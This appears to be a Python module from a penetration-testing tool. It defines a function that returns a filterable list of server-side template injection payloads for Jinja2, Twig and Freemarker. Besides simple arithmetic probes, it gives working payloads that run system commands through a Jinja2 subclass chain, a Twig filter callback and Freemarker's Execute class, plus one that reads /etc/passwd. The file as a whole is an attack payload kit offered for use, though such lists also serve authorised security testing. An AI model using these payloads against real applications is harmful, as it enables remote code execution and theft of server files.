def generate_payloads(filters=None):
    all_payloads = [
        # Jinja2
        {
            "type": "Jinja2 - Simple injection",
            "payload": "{{7*7}}",
            "description": "Basic template injection, returns 49.",
            "platform": "web",
            "engine": "jinja2"
        },
        {
            "type": "Jinja2 - Config dump",
            "payload": "{{config}}",
            "description": "Dumps Flask/Jinja2 configuration.",
            "platform": "web",
            "engine": "jinja2"
        },
        {
            "type": "Jinja2 - Subprocess execution",
            "payload": "{{''.__class__.__mro__[1].__subclasses__()[408]('id',shell=True,stdout=-1).communicate()}}",
            "description": "Attempts to execute system command (requires correct index).",
            "platform": "linux",
            "engine": "jinja2"
        },
        # Twig
        {
            "type": "Twig - Math expression",
            "payload": "{{7*7}}",
            "description": "Basic injection in Twig templates.",
            "platform": "web",
            "engine": "twig"
        },
        {
            "type": "Twig - _self access",
            "payload": "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
            "description": "Command execution via filter callback.",
            "platform": "linux",
            "engine": "twig"
        },
        # Freemarker
        {
            "type": "Freemarker - Assignment",
            "payload": "${7*7}",
            "description": "Basic arithmetic injection.",
            "platform": "web",
            "engine": "freemarker"
        },
        {
            "type": "Freemarker - Execute",
            "payload": "<#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}",
            "description": "Command execution in Freemarker.",
            "platform": "linux",
            "engine": "freemarker"
        },
        {
            "type": "Freemarker - File read",
            "payload": "${'freemarker.template.utility.ObjectConstructor'?new()('java.io.File','/etc/passwd')?read()?join('')}",
            "description": "Reads system file.",
            "platform": "linux",
            "engine": "freemarker"
        }
    ]
    if not filters: return all_payloads
    filtered = []
    for p in all_payloads:
        match = True
        if 'type' in filters and filters['type'].lower() not in p['type'].lower(): match = False
        if 'platform' in filters and p.get('platform') != filters['platform']: match = False
        if 'engine' in filters and p.get('engine') != filters['engine']: match = False
        if match: filtered.append(p)
    return filtered
